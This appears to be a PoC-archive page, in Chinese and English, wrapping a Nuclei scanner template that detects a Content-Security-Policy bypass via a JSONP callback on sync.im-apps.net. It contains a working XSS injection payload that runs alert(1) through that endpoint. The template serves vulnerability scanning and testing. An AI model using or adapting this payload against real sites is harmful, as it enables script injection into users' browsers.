---
title: 'im-apps-sync-csp-bypass: Content-Security-Policy Bypass - IM Apps Sync'
cve: ''
severity: 中危
type: ''
vendor: ''
product: im-apps-sync
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/im-apps-sync-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/hOD6twpPvc-nopmpRNeMH0-LB5_7BH2ZYDY5T8ykef7gyu7OdQxgeLcTvhbfSUw5m2mC6ygVmv-GzhScS0urwmAlKHilc0mvCAFP0fPzhyTFOtlZR2oeo-8
references:
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass
---

# im-apps-sync-csp-bypass: Content-Security-Policy Bypass - IM Apps Sync

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hOD6twpPvc-nopmpRNeMH0-LB5_7BH2ZYDY5T8ykef7gyu7OdQxgeLcTvhbfSUw5m2mC6ygVmv-GzhScS0urwmAlKHilc0mvCAFP0fPzhyTFOtlZR2oeo-8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：im-apps-sync
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: im-apps-sync-csp-bypass

info:
  name: Content-Security-Policy Bypass - IM Apps Sync
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,im-apps-sync,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "im-apps.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: im_apps_sync_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://sync.im-apps.net/imid/segment?callback=alert(1)&token=VXoW9wEaCAYxiIkb8Mzm7Q"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "im_apps_sync_csp_xss == true"
# digest: 4a0a00473045022100ec250ece757092b7c8388572640fbf7f143c40017ea693e144448a4209427cab02204f71f2931c0ff7b90da512af3d979f2e6c673f63acab7943a206df699117b70c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_im-apps-sync-csp-bypass-content-security-policy-bypass-im-apps-sync.yaml`](../../pocs/2025/2025_im-apps-sync-csp-bypass-content-security-policy-bypass-im-apps-sync.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/im-apps-sync-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass
